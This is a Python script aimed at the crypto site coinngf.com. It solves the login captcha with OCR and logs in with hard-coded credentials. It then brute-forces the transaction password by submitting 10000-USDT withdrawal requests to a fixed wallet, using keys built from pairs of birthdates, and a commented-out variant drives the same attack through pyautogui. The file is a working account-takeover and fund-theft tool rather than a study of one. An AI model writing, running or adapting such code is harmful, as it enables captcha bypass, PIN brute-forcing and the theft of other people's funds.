# -*- coding: utf-8 -*-
"""
Created on Fri Aug  8 20:06:54 2025

@author: tim
"""

#import pyautogui
import time
import requests
import json
from datetime import date,datetime, timedelta
import easyocr
import re
from PIL import Image
import io, os
fa_start_date = date(1980, 1, 1)
fa_end_date = date(2007, 1, 1)
son_start_date = date(2000, 1, 1)
son_end_date = date(2025, 4, 30)

baseword = "0816"
url = "https://coinngf.com/index/withdraw/withdraw.html"

# Request headers
request_headers = {
"content-type":"application/json; charset=UTF-8",
"cookie":"ssid=c82da262922d9ee8b023cb154b00a896; lang=en; _ss_s_uid=2469f1b554d8db33393463a6e6623c12",
}
# cords = pyautogui.locateCenterOnScreen("confirm.png")
# time.sleep(1)
# pyautogui.click(cords)
"""
login_url = "https://coinngf.com/index/passport/login.html"
login_headers = {"content-type":"application/x-www-form-urlencoded; charset=UTF-8"}
img=requests.get('https://coinngf.com/index/passport/captcha.html').content
with open('images/test.jpeg','wb') as imgfile:
    imgfile.write(img)
reader = easyocr.Reader(['en'], gpu=True)
verifystring = reader.readtext('images/test.jpeg', detail=0, paragraph=False)
verifystring = ''.join(verifystring)
print(f"{verifystring=}")
verifycode = re.findall(r'\d+', verifystring)
verifycode = ''.join(verifycode)
print(f"{verifycode=}")
login_payload = {"phone_mob":"TT0816","pwd":"FC0211","captcha":verifycode[0]}

login_response = requests.post(login_url, headers=login_headers, data=login_payload)

login_result = json.loads(login_response.text)
print(login_result)
"""
session = requests.Session()
login_headers = {"content-type":"application/x-www-form-urlencoded; charset=UTF-8"}
# Step 2: Get captcha image
captcha_url = 'https://coinngf.com/index/passport/captcha.html'
captcha_response = session.get(captcha_url)

# Save and read captcha image

if not os.path.exists('images'):
    os.makedirs('images')
with open('images/test.jpeg','wb') as imgfile:
    imgfile.write(captcha_response.content)

# Step 3: Solve captcha
reader = easyocr.Reader(['en'], gpu=True)
verifystring = reader.readtext('images/test.jpeg', detail=0, paragraph=False)
verifystring = ''.join(verifystring)
print(f"{verifystring=}")
verifycode = re.findall(r'\d+', verifystring)
verifycode = ''.join(verifycode)
print(f"{verifycode=}")

# Step 4: Prepare login data
login_url = "https://coinngf.com/index/passport/login.html"
login_payload = {"phone_mob":"TT0816","pwd":"FC0211","captcha":verifycode}

# Step 5: Send login request
response = session.post(login_url, data=login_payload, headers=login_headers)
print(f"Login response status code: {response}")
login_result = json.loads(response.text)
print(login_result)

withdrawurl = "https://coinngf.com/index/withdraw/withdraw.html"
payload = {
    "money": "10000",
    "wallet_type": "erc20",
    "usdt_wallet": "0x70a3bdbc51c6bb494db23d69662a809fe6f0cb86",
    "paypwd":"1111"
}

response = session.post(withdrawurl, data=payload)
result = json.loads(response.text)
print(result["msg"])

def auto_login():
    img=requests.get('https://coinngf.com/index/passport/captcha.html').content

def loop_run_pwd():
    for i in range((fa_end_date-fa_start_date).days):
        FBD = (fa_start_date+timedelta(days=i)).strftime("%y%m%d")
        #print(FBD)
        for j in range((son_end_date-son_start_date).days):
            SBD = (son_start_date+timedelta(days=j)).strftime("%y%m%d")
            key = f"{FBD}{SBD}"
            if int(key) <800123171114:
                continue
            payload = {
                "money": "10000",
                "wallet_type": "erc20",
                "usdt_wallet": "0x70a3bdbc51c6bb494db23d69662a809fe6f0cb86",
                "paypwd":f"{key}"
            }
            response = requests.post(url, headers=request_headers, json=payload)
            result = json.loads(response.text)
            if result["msg"] == "Incorrect Transaction Password":
                print(f"{key} fail \r", end="")
            else:
                print(f"{key} password found")
                
# for h in range(1, 13):
#     for k in range(3, 32):
#         for i in range(1, 13):
#             for j in range(1, 32):
#                 key = f"{h:02d}{k:02d}{i:02d}{j:02d}"
#                 if int(key) <0:
#                     continue
#                 # try:
#                 #     pyautogui.click(x=534, y=603, button="left")
#                 #     time.sleep(2)
#                 #     pyautogui.hotkey('ctrl', 'a')
#                 #     time.sleep(1)
#                 #     pyautogui.write(key)
#                 #     time.sleep(1)
#                 #     cords = pyautogui.locateCenterOnScreen("confirm.png")
#                 #     time.sleep(1)
#                 #     pyautogui.click(cords)
#                 #     print(f"{key} fail")   
#                 #     time.sleep(4)
#                 # except Exception as E:
#                 #     print(key)
#                 #     raise ValueError("password found")
#                 payload = {
#                     "money": "10000",
#                     "wallet_type": "erc20",
#                     "usdt_wallet": "0x70a3bdbc51c6bb494db23d69662a809fe6f0cb86",
#                     "paypwd":f"{key}"
#                 }
#                 response = requests.post(url, headers=request_headers, json=payload)
#                 result = json.loads(response.text)
#                 if result["msg"] == "Incorrect Transaction Password":
#                     print(f"{key} fail \r", end="")
#                 else:
#                     print(f"{key} password found")
                    

# URL


# Payload (JSON)


# Send POST request

""" 
# Print request details
print("=== Request Headers ===")
for k, v in response.request.headers.items():
    print(f"{k}: {v}")

print("\n=== Request Body ===")
print(response.request.body)

# Print response details
print("\n=== Response Status Code ===")
print(response.status_code)

print("\n=== Response Headers ===")
for k, v in response.headers.items():
    print(f"{k}: {v}")

print("\n=== Response Body ===")
print(response.text) 
"""